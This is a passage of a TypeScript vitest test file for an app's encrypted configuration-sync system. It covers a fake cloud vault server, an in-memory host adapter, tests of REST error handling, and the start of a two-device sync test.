import { createHash } from 'node:crypto'
import { mkdir, mkdtemp, readdir, readFile, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type { AgentId } from '@shared/agents'
import { DEFAULT_BOT_LIMITS, type Bot } from '@shared/bots'
import {
  CONFIG_SYNC_COLLECTION_DOMAINS,
  CONFIG_SYNC_DOMAINS,
  CONFIG_SYNC_SCHEMA_VERSION,
  decodeSyncItemId,
  encodeSyncItemId,
  isValidSyncItemId,
  SYNC_HASHED_ITEM_ID_PREFIX,
  type ConfigSyncDomain,
  type SyncDeleteResult,
  type SyncOptionalDomains,
  type SyncPeerChangeNotification,
  type SyncPeerNotifier,
  type SyncPutResult,
  type SyncRemoteGetResult,
  type SyncRemoteItemMeta,
  type SyncRemoteStatus,
  type SyncStorageBackend,
} from '@shared/config-sync'
import type {
  HostSyncDeletedMemory,
  HostSyncMemoryEntry,
  HostSyncProjectMetaItem,
  SyncUnavailableScope,
  HostSyncModelProviderItem,
} from '@shared/config-sync-bridge'
import type { MarketServer, MarketSkill } from '@shared/marketplace'
import type { InstalledKettuPlugin } from '@shared/plugins'
import { receiveKeptRuns } from '@shared/kept-runs'
import type { ModelProvider, ProviderModel } from '@shared/providers'
import type { Routine } from '@shared/routines'
import { DEFAULT_SETTINGS } from '@shared/settings'
import type { ManagedSshServer, SshCredentialSecret } from '@shared/ssh-vault'
import type { CustomModelTier } from '@shared/workflow'
import { syncedModels } from '../../agent-host/providers/model-edits'
import { portableProjectKeyForLabel } from '../../agent-host/sync-bridge'
import { SettingsStore } from '../settings'
import { KettuCloudSyncBackend, SyncBackendError } from './cloud-backend'
import { decryptSyncJson, encryptSyncJson, InMemorySyncKeyStore } from './crypto'
import { DesktopLocalSyncAdapter } from './local-adapter'
import {
  ConfigSyncManager,
  SyncRollbackError,
  type LocalSyncAdapter,
  type SyncApplyBatch,
  type SyncApplyResult,
  type SyncRestoreContext,
} from './manager'
import { SyncBackupStore } from './merge'
import {
  applyPortableSettings,
  type ExportedSyncItems,
  type LocalBotOwnerIdentity,
  type LocalBotPersonaInput,
  type LocalHostsNetworkInput,
  type LocalSecretsVaultInput,
  type LocalSyncInput,
  type PortableBotPersonaItem,
  type PortableClientPrefsItem,
  type PortableHostsNetworkItem,
  type PortableMemoryItem,
  type PortableSecretItem,
  type PortableTasksBoardItem,
} from './provider'

const tempDirs: string[] = []

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!
    await rm(dir, { recursive: true, force: true })
  }
})

/** 完整模拟官方云端 REST 密文库行为（支持代次、ETag 乐观锁、410 墓碑、403 Pro 门禁与重置）。 */
class FakeSyncVaultServer implements SyncStorageBackend {
  readonly id: string
  vaultGeneration = 1
  proRequired = false
  /** 模拟官方 kettu-cloud / KettuAI/relay 的严格 `isValidSyncItemId` 校验（默认开启）。 */
  strictItemIdValidation: boolean
  private revision = 0
  readonly store = new Map<
    string,
    {
      domain: ConfigSyncDomain
      itemId: string
      schemaVersion: number
      etag: string
      revision: number
      updatedAt: number
      deleted: boolean
      ciphertext: Uint8Array | null
      deviceId: string | null
    }
  >()

  constructor(id = 'fake-cloud', options: { strictItemIdValidation?: boolean } = {}) {
    this.id = id
    this.strictItemIdValidation = options.strictItemIdValidation ?? true
  }

  private assertValidItemId(itemId: string): void {
    if (this.strictItemIdValidation && !isValidSyncItemId(itemId)) {
      throw new SyncBackendError('http_error', 'Invalid sync itemId.', { status: 400 })
    }
  }

  private k(domain: ConfigSyncDomain, itemId: string): string {
    return `${domain}\0${itemId}`
  }

  private usedBytes(): number {
    let total = 0
    for (const item of this.store.values()) {
      if (!item.deleted && item.ciphertext) total += item.ciphertext.byteLength
    }
    return total
  }

  async status(): Promise<SyncRemoteStatus> {
    if (this.proRequired) {
      return {
        enabled: false,
        proRequired: true,
        vaultGeneration: 0,
        cursor: 0,
        usedBytes: 0,
        quotaBytes: null,
      }
    }
    return {
      enabled: true,
      vaultGeneration: this.vaultGeneration,
      cursor: this.revision,
      usedBytes: this.usedBytes(),
      quotaBytes: 20 * 1024 * 1024,
    }
  }

  async list(params?: {
    domain?: ConfigSyncDomain
    since?: number
    includeDeleted?: boolean
  }): Promise<{ vaultGeneration: number; nextCursor: number; items: SyncRemoteItemMeta[] }> {
    const since = params?.since ?? 0
    const items: SyncRemoteItemMeta[] = []
    for (const entry of this.store.values()) {
      if (params?.domain && entry.domain !== params.domain) continue
      if (entry.revision <= since) continue
      if (entry.deleted && !params?.includeDeleted) continue
      items.push({
        domain: entry.domain,
        itemId: entry.itemId,
        schemaVersion: entry.schemaVersion,
        etag: entry.etag,
        revision: entry.revision,
        updatedAt: entry.updatedAt,
        deleted: entry.deleted,
        sizeBytes: entry.ciphertext?.byteLength ?? 0,
        deviceId: entry.deviceId,
      })
    }
    items.sort((a, b) => a.revision - b.revision)
    return {
      vaultGeneration: this.vaultGeneration,
      nextCursor: this.revision,
      items,
    }
  }

  async get(domain: ConfigSyncDomain, itemId: string): Promise<SyncRemoteGetResult> {
    this.assertValidItemId(itemId)
    const entry = this.store.get(this.k(domain, itemId))
    if (!entry) return null
    if (entry.deleted) {
      return {
        deleted: true,
        revision: entry.revision,
        updatedAt: entry.updatedAt,
        etag: entry.etag,
      }
    }
    return {
      deleted: false,
      domain: entry.domain,
      itemId: entry.itemId,
      schemaVersion: entry.schemaVersion,
      vaultGeneration: this.vaultGeneration,
      etag: entry.etag,
      revision: entry.revision,
      updatedAt: entry.updatedAt,
      ciphertext: new Uint8Array(entry.ciphertext!),
      deviceId: entry.deviceId,
    }
  }

  async put(params: {
    domain: ConfigSyncDomain
    itemId: string
    schemaVersion: number
    vaultGeneration: number
    ciphertext: Uint8Array
    ifMatch?: string
    ifNoneMatch?: '*'
    deviceId?: string
  }): Promise<SyncPutResult> {
    this.assertValidItemId(params.itemId)
    if (this.proRequired) return { ok: false, reason: 'pro_required' }
    if (params.vaultGeneration !== this.vaultGeneration) {
      return {
        ok: false,
        reason: 'vault_generation_mismatch',
        serverGeneration: this.vaultGeneration,
      }
    }
    const existing = this.store.get(this.k(params.domain, params.itemId))
    if (params.ifNoneMatch === '*' && existing && !existing.deleted) {
      return { ok: false, reason: 'etag_mismatch', currentEtag: existing.etag }
    }
    if (params.ifMatch && existing && !existing.deleted && existing.etag !== params.ifMatch) {
      return { ok: false, reason: 'etag_mismatch', currentEtag: existing.etag }
    }
    this.revision += 1
    const etag = `"${createHash('sha256').update(params.ciphertext).digest('hex').slice(0, 16)}-${this.revision}"`
    const updatedAt = Date.now()
    this.store.set(this.k(params.domain, params.itemId), {
      domain: params.domain,
      itemId: params.itemId,
      schemaVersion: params.schemaVersion,
      etag,
      revision: this.revision,
      updatedAt,
      deleted: false,
      ciphertext: new Uint8Array(params.ciphertext),
      deviceId: params.deviceId ?? null,
    })
    return {
      ok: true,
      etag,
      revision: this.revision,
      updatedAt,
      vaultGeneration: this.vaultGeneration,
      usedBytes: this.usedBytes(),
    }
  }

  async delete(params: {
    domain: ConfigSyncDomain
    itemId: string
    vaultGeneration: number
    ifMatch?: string
  }): Promise<SyncDeleteResult> {
    this.assertValidItemId(params.itemId)
    if (this.proRequired) return { ok: false, reason: 'pro_required' }
    if (params.vaultGeneration !== this.vaultGeneration) {
      return {
        ok: false,
        reason: 'vault_generation_mismatch',
        serverGeneration: this.vaultGeneration,
      }
    }
    const existing = this.store.get(this.k(params.domain, params.itemId))
    if (!existing) return { ok: false, reason: 'not_found' }
    if (params.ifMatch && !existing.deleted && existing.etag !== params.ifMatch) {
      return { ok: false, reason: 'etag_mismatch', currentEtag: existing.etag }
    }
    this.revision += 1
    const updatedAt = Date.now()
    existing.deleted = true
    existing.ciphertext = null
    existing.revision = this.revision
    existing.updatedAt = updatedAt
    return {
      ok: true,
      revision: this.revision,
      updatedAt,
      vaultGeneration: this.vaultGeneration,
      usedBytes: this.usedBytes(),
    }
  }

  async reset(): Promise<{ vaultGeneration: number; usedBytes: number }> {
    this.store.clear()
    this.vaultGeneration += 1
    this.revision = 0
    return { vaultGeneration: this.vaultGeneration, usedBytes: 0 }
  }
}

/** 模拟一台主机的本地配置状态适配器。 */
class InMemoryHostAdapter implements LocalSyncAdapter {
  settings: Record<string, unknown> = {}
  themes = new Map<string, { id: string; catalogVersion: string }>()
  skillRefs = new Map<string, MarketSkill>()
  workflows = new Map<string, { id: string; name: string; content: string }>()
  commandsRoles = new Map<
    string,
    { id: string; kind: 'command' | 'role'; name: string; content: string }
  >()
  mcpServers = new Map<string, MarketServer>()
  plugins = new Map<string, InstalledKettuPlugin>()
  botOwner: LocalBotOwnerIdentity | undefined = undefined
  botPersonas = new Map<string, LocalBotPersonaInput>()
  routines = new Map<string, Routine>()
  modelProviders = new Map<string, ModelProvider>()
  failProviderMove = false
  memories = new Map<string, HostSyncMemoryEntry>()
  /** What the user deleted, which the agent host tells apart from what is only missing. */
  deletedMemories: HostSyncDeletedMemory[] = []
  secretsVault: LocalSecretsVaultInput | undefined = undefined
  hostsNetwork: LocalHostsNetworkInput | undefined = undefined
  tasksBoard = new Map<string, HostSyncProjectMetaItem>()
  unavailableScopes: SyncUnavailableScope[] = []
  appliedBatches: SyncApplyBatch[] = []

  forget(itemId: string): void {
    this.deletedMemories.push({ ...this.memories.get(itemId)!, content: '' })
    this.memories.delete(itemId)
  }

  async readLocalInput(): Promise<LocalSyncInput> {
    return {
      settings: structuredClone(this.settings),
      themes: [...this.themes.values()].map((t) => structuredClone(t)),
      skills: {
        refs: [...this.skillRefs.values()].map((s) => structuredClone(s)),
      },
      workflows: [...this.workflows.values()].map((w) => structuredClone(w)),
      commandsRoles: [...this.commandsRoles.values()].map((c) => structuredClone(c)),
      mcp: { servers: [...this.mcpServers.values()].map((s) => structuredClone(s)) },
      plugins: [...this.plugins.values()].map((p) => structuredClone(p)),
      optional: {
        ...(this.botOwner ? { botOwner: structuredClone(this.botOwner) } : {}),
        ...(this.botPersonas.size > 0
          ? { botPersonas: [...this.botPersonas.values()].map((b) => structuredClone(b)) }
          : {}),
        routines: [...this.routines.values()].map((r) => structuredClone(r)),
        modelProviders: [...this.modelProviders.values()].map((p) => structuredClone(p)),
      },
      ...(this.memories.size > 0
        ? { memories: [...this.memories.values()].map((m) => structuredClone(m)) }
        : {}),
      deletedMemories: this.deletedMemories,
      ...(this.secretsVault ? { secretsVault: structuredClone(this.secretsVault) } : {}),
      ...(this.hostsNetwork ? { hostsNetwork: structuredClone(this.hostsNetwork) } : {}),
      ...(this.tasksBoard.size > 0
        ? { tasksBoard: [...this.tasksBoard.values()].map((t) => structuredClone(t)) }
        : {}),
      ...(this.unavailableScopes.length > 0
        ? { unavailableScopes: [...this.unavailableScopes] }
        : {}),
    }
  }

  /** Like the app: the provider and its key change id together, or not at all. */
  async moveModelProvider(fromId: string, toId: string): Promise<void> {
    if (this.failProviderMove) throw new Error('agent host unavailable')
    const provider = this.modelProviders.get(fromId)!
    this.modelProviders.delete(fromId)
    this.modelProviders.set(toId, { ...provider, id: toId })
    const keys = this.secretsVault?.providerKeys
    if (keys?.[fromId]) {
      keys[toId] = keys[fromId]
      delete keys[fromId]
      const addresses = this.secretsVault?.providerKeyAddresses
      if (addresses?.[fromId]) {
        addresses[toId] = addresses[fromId]
        delete addresses[fromId]
      }
    }
  }

  async applyRemoteChanges(batch: SyncApplyBatch): Promise<void> {
    this.appliedBatches.push(structuredClone(batch))
    if (Object.keys(batch.settings).length > 0) {
      this.settings = applyPortableSettings(this.settings, batch.settings)
    }
    for (const u of batch.upserts) {
      if (u.domain === 'themes') {
        const val = u.value as { kind: string; id: string; catalogVersion?: string }
        if (val.kind === 'catalog' && val.catalogVersion) {
          this.themes.set(u.itemId, { id: val.id, catalogVersion: val.catalogVersion })
        }
      } else if (u.domain === 'skills') {
        const val = u.value as { kind: string } & MarketSkill
        if (val.kind === 'ref') {
          this.skillRefs.set(u.itemId, val)
        }
      } else if (u.domain === 'workflows') {
        const val = u.value as { id: string; name: string; content: string }
        this.workflows.set(u.itemId, val)
      } else if (u.domain === 'commands-roles') {
        const val = u.value as {
          id: string
          kind: 'command' | 'role'
          name: string
          content: string
        }
        this.commandsRoles.set(u.itemId, val)
      } else if (u.domain === 'mcp') {
        const val = u.value as { kind: string; id: string } & MarketServer
        if (val.kind === 'server') {
          this.mcpServers.set(u.itemId, val)
        }
      } else if (u.domain === 'plugins') {
        const val = u.value as {
          id: string
          source: InstalledKettuPlugin['source']
          name: string
          title: string
          version: string | null
          revision: string | null
          origin: string | null
          enabled: boolean
          values?: InstalledKettuPlugin['values']
        }
        this.plugins.set(u.itemId, {
          id: `p${createHash('sha256').update(val.id).digest('hex').slice(0, 12)}`,
          source: structuredClone(val.source),
          development: false,
          enabled: val.enabled,
          installedAt: 1000,
          updatedAt: 2000,
          revision: val.revision,
          origin: val.origin,
          contents: {
            name: val.name,
            title: val.title,
            description: '',
            version: val.version,
            author: null,
            homepage: null,
            repository: null,
            license: null,
            titles: {},
            descriptions: {},
            kettu: null,
            icon: null,
            skills: [],
            servers: [],
            commands: [],
            roles: [],
            workflows: [],
            themes: [],
            templates: [],
            script: null,
            permissions: [],
            events: [],
            settings: [],
            tools: [],
            views: [],
            mentions: [],
            links: [],
            hooks: false,
            warnings: [],
          },
          kept: { skills: [], servers: [], workflows: [] },
          previous: null,
          held: null,
          updateError: null,
          values: structuredClone(val.values ?? {}),
          secretsSet: [],
        })
      } else if (u.domain === 'optional') {
        const val = u.value as { kind: string }
        if (val.kind === 'routine') {
          const next = val as unknown as Routine
          const { keptRunSessions, keepAllRunSessions, waitingKeptRunSessions } =
            this.routines.get(u.itemId) ?? next
          const kept = { keptRunSessions, keepAllRunSessions, waitingKeptRunSessions }
          this.routines.set(u.itemId, receiveKeptRuns({ ...next, ...kept }, next))
        } else if (val.kind === 'model_provider') {
          const provider = val as unknown as ModelProvider & { providerKind: ModelProvider['kind'] }
          const item = val as unknown as HostSyncModelProviderItem
          const before = this.modelProviders.get(provider.id)?.models ?? []
          this.modelProviders.set(provider.id, {
            ...provider,
            kind: provider.providerKind,
            models: syncedModels(provider.models, { ...item, replaces: u.replaces }, before),
          })
        } else if (val.kind === 'bot_persona') {
          const persona = val as PortableBotPersonaItem
          const existing = this.botPersonas.get(u.itemId)
          const bot: Bot = {
            id: persona.id,
            name: persona.name,
            handle: persona.handle,
            description: persona.description,
            avatar: structuredClone(persona.avatar),
            agentId: persona.agentId,
            model: persona.model,
            effort: persona.effort,
            grants: existing?.bot.grants ?? [],
            limits: structuredClone(persona.limits),
            paused: existing?.bot.paused ?? false,
            mainSessionId: existing?.bot.mainSessionId ?? null,
            chats: existing?.bot.chats ?? [],
            ...(persona.syncMode === 'replica' ? { syncMode: 'replica' } : {}),
            ...(persona.homeClaimedAt !== undefined
              ? { homeClaimedAt: persona.homeClaimedAt }
              : {}),
            createdAt: existing?.bot.createdAt ?? 1000,
            updatedAt: 2000,
          }
          this.botPersonas.set(u.itemId, { bot, roleMarkdown: persona.roleMarkdown })
        }
      } else if (u.domain === 'memory') {
        const val = u.value as PortableMemoryItem
        this.memories.set(u.itemId, structuredClone(val))
      } else if (u.domain === 'secrets') {
        const val = u.value as PortableSecretItem
        this.secretsVault ??= {}
        if (val.kind === 'provider_key') {
          this.secretsVault.providerKeys ??= {}
          this.secretsVault.providerKeys[val.providerId] = val.apiKey
          if (val.addresses) {
            this.secretsVault.providerKeyAddresses ??= {}
            this.secretsVault.providerKeyAddresses[val.providerId] = [...val.addresses]
          }
        } else if (val.kind === 'ssh_secret') {
          this.secretsVault.sshSecrets ??= {}
          this.secretsVault.sshSecrets[val.credentialId] = structuredClone(val.secret)
        } else if (val.kind === 'own_relay_key') {
          if (val.relayId || u.itemId.startsWith('service:own-relay-key:')) {
            const relayId = val.relayId ?? u.itemId.slice('service:own-relay-key:'.length)
            this.secretsVault.ownRelayKeys ??= {}
            this.secretsVault.ownRelayKeys[relayId] = val.accessKey
          } else {
            this.secretsVault.ownRelayKey = val.accessKey
          }
        } else if (val.kind === 'cloudflare_token') {
          this.secretsVault.cloudflareToken = val.apiToken
        }
      } else if (u.domain === 'hosts-network') {
        const val = u.value as PortableHostsNetworkItem
        this.hostsNetwork ??= {}
        if (val.kind === 'ssh_bookmark') {
          const list: ManagedSshServer[] = this.hostsNetwork.sshBookmarks
            ? [...this.hostsNetwork.sshBookmarks]
            : []
          const next: ManagedSshServer = {
            id: val.id,
            alias: val.alias,
            host: val.host,
            port: val.port,
            username: val.username,
            groups: [...val.groups],
            tier: val.tier,
            note: val.note,
            ...(val.jumpServerId ? { jumpServerId: val.jumpServerId } : {}),
            ...(val.hostKey ? { hostKey: { ...val.hostKey, verifiedAt: 2000 } } : {}),
            updatedAt: 2000,
          }
          const idx = list.findIndex((s) => s.id === next.id)
          if (idx >= 0) list[idx] = next
          else list.push(next)
          this.hostsNetwork.sshBookmarks = list
        } else if (val.kind === 'relay_prefs') {
          this.hostsNetwork.relayPrefs = {
            relayRegions: val.relayRegions ? [...val.relayRegions] : null,
            ownRelayEnabled: val.ownRelayEnabled,
            ownRelayUrl: val.ownRelayUrl,
            ownRelayPin: val.ownRelayPin,
            allowUserForwards: val.allowUserForwards,
            allowLanForwards: val.allowLanForwards,
            inboxRequireConfirm: val.inboxRequireConfirm,
            inboxMinFreeBytes: val.inboxMinFreeBytes,
          }
        }
      } else if (u.domain === 'tasks-board') {
        const val = u.value as PortableTasksBoardItem
        this.tasksBoard.set(u.itemId, structuredClone(val))
      } else if (u.domain === 'client-prefs') {
        const val = u.value as PortableClientPrefsItem
        if (val.kind === 'client_prefs') {
          this.settings = applyPortableSettings(this.settings, val.fields)
        }
      }
    }
    for (const d of batch.deletes) {
      if (d.domain === 'themes') this.themes.delete(d.itemId)
      if (d.domain === 'skills') this.skillRefs.delete(d.itemId)
      if (d.domain === 'workflows') this.workflows.delete(d.itemId)
      if (d.domain === 'commands-roles') this.commandsRoles.delete(d.itemId)
      if (d.domain === 'mcp') this.mcpServers.delete(d.itemId)
      if (d.domain === 'plugins') this.plugins.delete(d.itemId)
      if (d.domain === 'optional') {
        this.routines.delete(d.itemId)
        this.botPersonas.delete(d.itemId)
        if (d.itemId.startsWith('model-provider:')) {
          // Like the app: removing a provider clears its key too.
          const id = d.itemId.slice('model-provider:'.length)
          this.modelProviders.delete(id)
          if (this.secretsVault?.providerKeys) delete this.secretsVault.providerKeys[id]
        }
      }
      if (d.domain === 'memory') this.memories.delete(d.itemId)
      if (d.domain === 'secrets' && this.secretsVault) {
        if (d.itemId.startsWith('provider-key:') && this.secretsVault.providerKeys) {
          delete this.secretsVault.providerKeys[d.itemId.slice('provider-key:'.length)]
        } else if (d.itemId.startsWith('ssh-secret:') && this.secretsVault.sshSecrets) {
          delete this.secretsVault.sshSecrets[d.itemId.slice('ssh-secret:'.length)]
        } else if (d.itemId === 'service:own-relay-key') {
          this.secretsVault.ownRelayKey = null
        } else if (
          d.itemId.startsWith('service:own-relay-key:') &&
          this.secretsVault.ownRelayKeys
        ) {
          delete this.secretsVault.ownRelayKeys[d.itemId.slice('service:own-relay-key:'.length)]
        } else if (d.itemId === 'service:cloudflare-token') {
          this.secretsVault.cloudflareToken = null
        }
      }
      if (d.domain === 'hosts-network' && this.hostsNetwork) {
        if (d.itemId.startsWith('ssh-bookmark:') && this.hostsNetwork.sshBookmarks) {
          const id = d.itemId.slice('ssh-bookmark:'.length)
          this.hostsNetwork.sshBookmarks = this.hostsNetwork.sshBookmarks.filter((s) => s.id !== id)
        }
      }
      if (d.domain === 'tasks-board') this.tasksBoard.delete(d.itemId)
    }
  }

  async restoreBackupState(snapshotState: ExportedSyncItems): Promise<void> {
    this.settings = applyPortableSettings({}, snapshotState.settings)
    this.commandsRoles.clear()
    for (const [id, item] of Object.entries(snapshotState['commands-roles'])) {
      this.commandsRoles.set(id, structuredClone(item))
    }
  }
}

describe('KettuCloudSyncBackend REST contract', () => {
  it('speaks the /api/v1/sync REST endpoints and handles 403, 412, 409, 410, 413, and 507 cleanly', async () => {
    const calls: Array<{ url: string; method: string; headers: Record<string, string> }> = []
    let mode: 'ok' | 'pro' | 'etag' | 'gen' | 'tombstone' | 'quota507' | 'quota413' | 'quotaCode' =
      'ok'

    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === 'string' ? input : input.toString()
      const method = init?.method ?? 'GET'
      const headers = (init?.headers ?? {}) as Record<string, string>
      calls.push({ url, method, headers })

      if (mode === 'pro') {
        return new Response(JSON.stringify({ error: 'pro_required' }), {
          status: 403,
          headers: { 'Content-Type': 'application/json' },
        })
      }
      if (url.endsWith('/status')) {
        return new Response(
          JSON.stringify({
            enabled: true,
            vaultGeneration: 3,
            cursor: 12,
            usedBytes: 512,
            quotaBytes: 10240,
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        )
      }
      if (url.includes('/items?')) {
        return new Response(JSON.stringify({ vaultGeneration: 3, nextCursor: 15, items: [] }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        })
      }
      if (method === 'GET' && mode === 'tombstone') {
        return new Response(JSON.stringify({ revision: 9, updatedAt: 123456 }), {
          status: 410,
          headers: { 'Content-Type': 'application/json', ETag: '"tomb-9"' },
        })
      }
      if (method === 'GET') {
        return new Response(new Uint8Array([1, 2, 3, 4]), {
          status: 200,
          headers: {
            'Content-Type': 'application/octet-stream',
            ETag: '"etag-1"',
            'X-Sync-Schema-Version': '1',
            'X-Sync-Vault-Generation': '3',
            'X-Sync-Revision': '7',
            'X-Sync-Updated-At': '9000',
            'X-Sync-Device-Id': 'dev_remote',
          },
        })
      }
      if (method === 'PUT') {
        if (mode === 'etag') {
          return new Response(JSON.stringify({ error: 'etag_mismatch', currentEtag: '"etag-2"' }), {
            status: 412,
            headers: { 'Content-Type': 'application/json' },
          })
        }
        if (mode === 'gen') {
          return new Response(
            JSON.stringify({ error: 'vault_generation_mismatch', serverGeneration: 4 }),
            { status: 409, headers: { 'Content-Type': 'application/json' } },
          )
        }
        if (mode === 'quota507') {
          return new Response(
            JSON.stringify({
              error: 'quota_exceeded',
              message: 'Vault storage full',
              usedBytes: 10240,
              quotaBytes: 10240,
            }),
            { status: 507, headers: { 'Content-Type': 'application/json' } },
          )
        }
        if (mode === 'quota413') {
          return new Response(
            JSON.stringify({
              error: 'payload_too_large',
              message: 'Object exceeds limit',
            }),
            { status: 413, headers: { 'Content-Type': 'application/json' } },
          )
        }
        if (mode === 'quotaCode') {
          return new Response(
            JSON.stringify({
              code: 'quota_exceeded',
              usedBytes: 2048,
              quotaBytes: null,
            }),
            { status: 400, headers: { 'Content-Type': 'application/json' } },
          )
        }
        return new Response(
          JSON.stringify({ etag: '"etag-2"', revision: 8, updatedAt: 9100, vaultGeneration: 3 }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        )
      }
      if (method === 'POST' && url.endsWith('/reset')) {
        return new Response(JSON.stringify({ vaultGeneration: 4, usedBytes: 0 }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        })
      }
      return new Response(null, { status: 404 })
    }

    const backend = new KettuCloudSyncBackend({
      accountUrl: 'https://www.kettu.sh/',
      getAccessToken: async () => 'tok_live',
      deviceId: 'dev_test',
      fetch: mockFetch,
    })

    const st = await backend.status()
    expect(st.vaultGeneration).toBe(3)
    expect(calls[0]?.headers.Authorization).toBe('Bearer tok_live')

    const obj = await backend.get('settings', 'appearance')
    expect(obj && !obj.deleted ? [...obj.ciphertext] : null).toEqual([1, 2, 3, 4])

    const putOk = await backend.put({
      domain: 'settings',
      itemId: 'appearance',
      schemaVersion: 1,
      vaultGeneration: 3,
      ciphertext: new Uint8Array([9, 8]),
      ifMatch: '"etag-1"',
    })
    expect(putOk.ok).toBe(true)
    const putCall = calls.find((c) => c.method === 'PUT')
    expect(putCall?.headers['X-Sync-Schema-Version']).toBe('1')
    expect(putCall?.headers['X-Sync-Vault-Generation']).toBe('3')
    expect(putCall?.headers['If-Match']).toBe('"etag-1"')
    expect(putCall?.headers['X-Sync-Device-Id']).toBe('dev_test')

    mode = 'etag'
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([9]),
        ifMatch: '"old"',
      }),
    ).toEqual({ ok: false, reason: 'etag_mismatch', currentEtag: '"etag-2"' })

    mode = 'gen'
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([9]),
      }),
    ).toEqual({ ok: false, reason: 'vault_generation_mismatch', serverGeneration: 4 })

    mode = 'tombstone'
    expect(await backend.get('commands-roles', 'command:old')).toEqual({
      deleted: true,
      revision: 9,
      updatedAt: 123456,
      etag: '"tomb-9"',
    })

    mode = 'pro'
    expect((await backend.status()).proRequired).toBe(true)
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([1]),
      }),
    ).toEqual({ ok: false, reason: 'pro_required' })

    mode = 'quota507'
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([1]),
      }),
    ).toEqual({
      ok: false,
      reason: 'quota_exceeded',
      usedBytes: 10240,
      quotaBytes: 10240,
      message: 'Vault storage full',
    })

    mode = 'quota413'
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([1]),
      }),
    ).toEqual({
      ok: false,
      reason: 'quota_exceeded',
      message: 'Object exceeds limit',
    })

    mode = 'quotaCode'
    expect(
      await backend.put({
        domain: 'settings',
        itemId: 'appearance',
        schemaVersion: 1,
        vaultGeneration: 3,
        ciphertext: new Uint8Array([1]),
      }),
    ).toEqual({
      ok: false,
      reason: 'quota_exceeded',
      usedBytes: 2048,
      quotaBytes: null,
    })

    mode = 'ok'
    expect(await backend.reset()).toEqual({ vaultGeneration: 4, usedBytes: 0 })

    // 验证 KettuCloudSyncBackend 对所有非法字符与超长 itemId 均在路径段内发送严格合法的编码键
    const specialIds = [
      'ref:github:GaryLee271/agent-skills/skills/project-orchestration',
      'github:https://github.com/KettuAI/plugin',
      'command:中文 空格',
      'foo..bar',
      `github:https://github.com/org/${'long-segment-'.repeat(12)}end`,
    ]
    for (const rawId of specialIds) {
      calls.length = 0
      await backend.put({
        domain: 'skills',
        itemId: rawId,
        schemaVersion: 1,
        vaultGeneration: 4,
        ciphertext: new Uint8Array([1, 2]),
      })
      const reqUrl = new URL(calls[0]!.url)
      const wireSegment = decodeURIComponent(reqUrl.pathname.split('/').pop() ?? '')
      expect(isValidSyncItemId(wireSegment)).toBe(true)
      expect(wireSegment).toBe(encodeSyncItemId(rawId))
    }
  })
})

describe('ConfigSyncManager end-to-end two-device sync', () => {
  it('syncs two devices with key handoff, executable gate, routine forced-pause, backup rollback, 412 retry, 409 reset, and 403 Pro gate', async () => {
    const dirA = await makeTempDir('kettu-sync-a-')
    const dirB = await makeTempDir('kettu-sync-b-')
    const vault = new FakeSyncVaultServer('kettu-cloud')
    let clock = 1_700_000_000_000

    const adapterA = new InMemoryHostAdapter()
    adapterA.settings = {
      appearance: { theme: 'dark', zoom: 1.1 },
      general: { language: 'zh-CN', sendKey: 'mod-enter' },
    }
    adapterA.commandsRoles.set('command:review', {
      id: 'review',
      kind: 'command',
      name: 'review',
      content: '# Review changes',
    })
    adapterA.mcpServers.set('server:stdio-git', {
      id: 'stdio-git',
      name: 'git-local',
      title: 'Git Local',
      source: 'manual',
      version: null,
      on: true,
      agents: 'all',
      spec: { type: 'stdio', command: 'npx', args: ['-y', '@mcp/git'], env: [] },
    })
    adapterA.routines.set('routine:r-111111111111', {
      id: 'r-111111111111',
      name: 'Morning Digest',
      prompt: 'Summarize PRs',
      agentId: 'claude-code',
      projectPath: '/Users/alice/app',
      options: [],
      trigger: { kind: 'schedule', schedule: { kind: 'cron', expression: '0 9 * * *' } },
      scope: { level: 'read', web: false },
      timeLimitMinutes: 30,
      keptRunSessions: 25,
      enabled: true,
      createdAt: 100,
      updatedAt: 200,
      checkedThrough: 200,
    })

    const adapterB = new InMemoryHostAdapter()
    adapterB.settings = {
      appearance: { theme: 'light', zoom: 1.0 },
      general: { language: 'en', sendKey: 'enter' },
    }

    const managerA = new ConfigSyncManager({
      accountId: 'acc_sync_1',
      deviceId: 'dev_a',
      dataDir: dirA,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterA,
      optionalDomains: { routines: true },
      now: () => (clock += 100),
    })

    const managerB = new ConfigSyncManager({
      accountId: 'acc_sync_1',
      deviceId: 'dev_b',
      dataDir: dirB,
      keyStore: new InMemorySyncKeyStore(),
      backend: vault,
      adapter: adapterB,
      optionalDomains: { routines: true },
      now: () => (clock += 100),
    })

    // 未初始化主密钥时同步返回 locked
    expect((await managerA.sync()).status).toBe('locked')

    // 设备 A 初始化主密钥，通过限时防重放信封移交给设备 B
    await managerA.initializeNewKey()
    const handoff = await managerA.createKeyHandoff('dev_b')
    await managerB.acceptKeyHandoff(handoff)

    // 设备 A 首次推送
    const pushA = await managerA.sync()
    expect(pushA.status).toBe('ok')
    expect(pushA.pushed).toBeGreaterThanOrEqual(4)

    // 设备 B 首次拉取
    const pullB = await managerB.sync()
    expect(pullB.status).toBe('ok')
    expect(pullB.backupCreated).not.toBeNull()
